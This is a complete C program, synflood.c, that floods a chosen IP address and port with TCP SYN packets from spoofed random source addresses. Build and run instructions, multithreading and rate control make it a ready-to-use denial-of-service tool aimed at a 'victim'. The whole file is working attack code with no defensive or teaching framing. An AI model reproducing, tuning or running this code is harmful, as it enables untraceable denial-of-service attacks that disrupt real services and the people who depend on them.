/*
 * synflood.c - TCP SYN flood with full source spoofing (Linux sender).
 *
 * Build:  gcc -O2 -march=native -pthread -o synflood synflood.c
 * Run:    sudo ./synflood <dst-ip> <dst-port> [threads] [pps] [ttl]
 *
 * Why a separate Linux version: Windows blocks raw TCP sends behind driver
 * policy and caps you at a few tens of thousands of pps. On Linux a
 * SOCK_RAW/IPPROTO_RAW socket with IP_HDRINCL has no such cap and no admin
 * filter beyond CAP_NET_RAW. This is the sender you use when volume matters.
 *
 * Included per-packet:
 *   - random (or fixed) spoofed source, random source port, random ISN
 *   - correct IP header checksum
 *   - correct TCP checksum over the pseudo-header
 *   - correct TCP options? none: bare 20-byte header with SYN only, which is
 *     legal and cheaper (no MSS option means the victim uses its default MSS)
 *
 * Rate control: burst of N packets then usleep for the remainder of the
 * 1/20s slot. sleep-per-packet would cap you at ~1k pps on a non-RT kernel.
 */

#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <netinet/in.h>
#include <pthread.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <time.h>
#include <unistd.h>

#define PKT_LEN 40
#define SLOTS_PER_SEC 20

static volatile int g_stop = 0;
static volatile uint64_t g_sent = 0;
static volatile uint64_t g_err = 0;

struct arg {
    struct sockaddr_in dst;
    uint32_t dst_be;
    uint16_t dport_be;
    uint8_t ttl;
    uint32_t pps;
    uint32_t seed;
    int thread_id;
};

static struct timespec g_t0;

static double now_s(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (ts.tv_sec - g_t0.tv_sec) + (ts.tv_nsec - g_t0.tv_nsec) / 1e9;
}

static inline uint64_t xs64(uint64_t *s) {
    uint64_t x = *s;
    x ^= x >> 12;
    x ^= x << 25;
    x ^= x >> 27;
    *s = x;
    return x * 0x2545F4914F6CDD1DULL;
}

static uint16_t csum(const void *data, size_t len) {
    const uint8_t *p = data;
    uint32_t sum = 0;
    while (len > 1) {
        sum += ((uint32_t)p[0] << 8) | p[1];
        p += 2;
        len -= 2;
    }
    if (len) sum += (uint32_t)p[0] << 8;
    while (sum >> 16) sum = (sum & 0xFFFF) + (sum >> 16);
    return (uint16_t)~sum;
}

static void build(uint8_t *pkt, uint32_t src_be, uint32_t dst_be,
                  uint16_t sport_be, uint16_t dport_be, uint32_t seq,
                  uint8_t ttl) {
    memset(pkt, 0, PKT_LEN);
    pkt[0] = 0x45;
    pkt[1] = 0x00;
    *(uint16_t *)(pkt + 2) = htons(PKT_LEN);
    *(uint16_t *)(pkt + 4) = htons((uint16_t)(seq & 0xFFFF)); /* id */
    *(uint16_t *)(pkt + 6) = htons(0x4000);                   /* DF */
    pkt[8] = ttl;
    pkt[9] = 6;
    *(uint32_t *)(pkt + 12) = src_be;
    *(uint32_t *)(pkt + 16) = dst_be;
    *(uint16_t *)(pkt + 10) = csum(pkt, 20);

    *(uint16_t *)(pkt + 20) = sport_be;
    *(uint16_t *)(pkt + 22) = dport_be;
    *(uint32_t *)(pkt + 24) = htonl(seq);
    *(uint32_t *)(pkt + 28) = 0;
    pkt[32] = 0x50;
    pkt[33] = 0x02; /* SYN */
    *(uint16_t *)(pkt + 34) = htons(64240);
    *(uint16_t *)(pkt + 36) = 0;
    *(uint16_t *)(pkt + 38) = 0;

    uint8_t pseudo[12 + 20];
    memcpy(pseudo, pkt + 12, 8);
    pseudo[8] = 0;
    pseudo[9] = 6;
    *(uint16_t *)(pseudo + 10) = htons(20);
    memcpy(pseudo + 12, pkt + 20, 20);
    *(uint16_t *)(pkt + 36) = csum(pseudo, sizeof(pseudo));
}

static void *worker(void *v) {
    struct arg *a = v;
    int s = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (s < 0) {
        perror("socket (need root / CAP_NET_RAW)");
        return NULL;
    }
    int one = 1;
    if (setsockopt(s, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one)) < 0) {
        perror("IP_HDRINCL");
        close(s);
        return NULL;
    }
    int snd = 8 << 20;
    setsockopt(s, SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));

    uint64_t rng = a->seed ? a->seed : (uint64_t)time(NULL) ^ (uint64_t)getpid() ^ (a->thread_id * 7919ULL);
    uint8_t pkt[PKT_LEN];
    uint32_t per_thread = a->pps;
    uint32_t burst = per_thread / SLOTS_PER_SEC;
    if (burst < 1) burst = 1;
    uint64_t slot_us = (uint64_t)burst * 1000000ULL / per_thread;

    struct timespec next;
    clock_gettime(CLOCK_MONOTONIC, &next);

    uint64_t local = 0;
    while (!g_stop) {
        /* wait for this slot */
        struct timespec cur;
        clock_gettime(CLOCK_MONOTONIC, &cur);
        if (cur.tv_sec < next.tv_sec ||
            (cur.tv_sec == next.tv_sec && cur.tv_nsec < next.tv_nsec)) {
            struct timespec diff = {next.tv_sec - cur.tv_sec,
                                    next.tv_nsec - cur.tv_nsec};
            if (diff.tv_nsec < 0) {
                diff.tv_nsec += 1000000000L;
                diff.tv_sec -= 1;
            }
            nanosleep(&diff, NULL);
        }
        next.tv_nsec += (long)(slot_us * 1000);
        while (next.tv_nsec >= 1000000000L) {
            next.tv_nsec -= 1000000000L;
            next.tv_sec += 1;
        }

        for (uint32_t i = 0; i < burst && !g_stop; i++) {
            uint64_t r = xs64(&rng);
            uint32_t src = htonl(((uint32_t)(1 + (r & 0xDF)) << 24) |
                                 ((uint32_t)((r >> 8) & 0xFF) << 16) |
                                 ((uint32_t)((r >> 16) & 0xFF) << 8) |
                                 (uint32_t)(1 + ((r >> 24) % 254)));
            uint16_t sport = htons((uint16_t)(1024 + ((r >> 32) % 64000)));
            uint32_t seq = (uint32_t)(r >> 20);
            build(pkt, src, a->dst_be, sport, a->dport_be, seq, a->ttl);
            if (sendto(s, pkt, PKT_LEN, 0, (struct sockaddr *)&a->dst,
                       sizeof(a->dst)) < 0) {
                __sync_fetch_and_add(&g_err, 1);
            } else {
                local++;
                if (local >= 2048) {
                    __sync_fetch_and_add(&g_sent, local);
                    local = 0;
                }
            }
        }
        __sync_fetch_and_add(&g_sent, local);
        local = 0;
    }
    close(s);
    return NULL;
}

static void on_sig(int sig) {
    (void)sig;
    g_stop = 1;
}

int main(int argc, char **argv) {
    if (argc < 3) {
        fprintf(stderr, "usage: %s <dst-ip> <dst-port> [threads] [pps] [ttl]\n", argv[0]);
        return 2;
    }
    clock_gettime(CLOCK_MONOTONIC, &g_t0);

    struct arg base;
    memset(&base, 0, sizeof(base));
    base.dst.sin_family = AF_INET;
    base.dst.sin_port = htons((uint16_t)atoi(argv[2]));
    if (inet_pton(AF_INET, argv[1], &base.dst.sin_addr) != 1) {
        fprintf(stderr, "bad dst ip\n");
        return 2;
    }
    base.dst_be = base.dst.sin_addr.s_addr;
    base.dport_be = base.dst.sin_port;
    int threads = argc > 3 ? atoi(argv[3]) : 4;
    uint32_t pps = argc > 4 ? (uint32_t)strtoul(argv[4], NULL, 10) : 50000;
    base.ttl = argc > 5 ? (uint8_t)atoi(argv[5]) : 64;
    if (threads < 1) threads = 1;

    signal(SIGINT, on_sig);
    signal(SIGTERM, on_sig);

    printf("[*] %s:%s threads=%d pps=%u ttl=%u\n", argv[1], argv[2], threads, pps, base.ttl);
    printf("[*] raw socket - needs root. ctrl-c to stop.\n\n");

    pthread_t *th = calloc(threads, sizeof(pthread_t));
    struct arg *args = calloc(threads, sizeof(struct arg));
    for (int i = 0; i < threads; i++) {
        args[i] = base;
        args[i].pps = pps / (uint32_t)threads;
        if (args[i].pps < 1) args[i].pps = 1;
        args[i].seed = (uint64_t)time(NULL) ^ (uint64_t)(i * 7919 + 1);
        args[i].thread_id = i;
        pthread_create(&th[i], NULL, worker, &args[i]);
    }

    uint64_t last = 0;
    while (!g_stop) {
        sleep(1);
        uint64_t s = g_sent;
        double t = now_s();
        printf("%6.0fs sent=%12llu %8.0f pps errors=%llu\n", t,
               (unsigned long long)s, t > 0 ? (double)s / t : 0.0,
               (unsigned long long)g_err);
        last = s;
        (void)last;
    }
    for (int i = 0; i < threads; i++) pthread_join(th[i], NULL);
    printf("\n[=] total %llu packets, %llu send errors\n",
           (unsigned long long)g_sent, (unsigned long long)g_err);
    return 0;
}
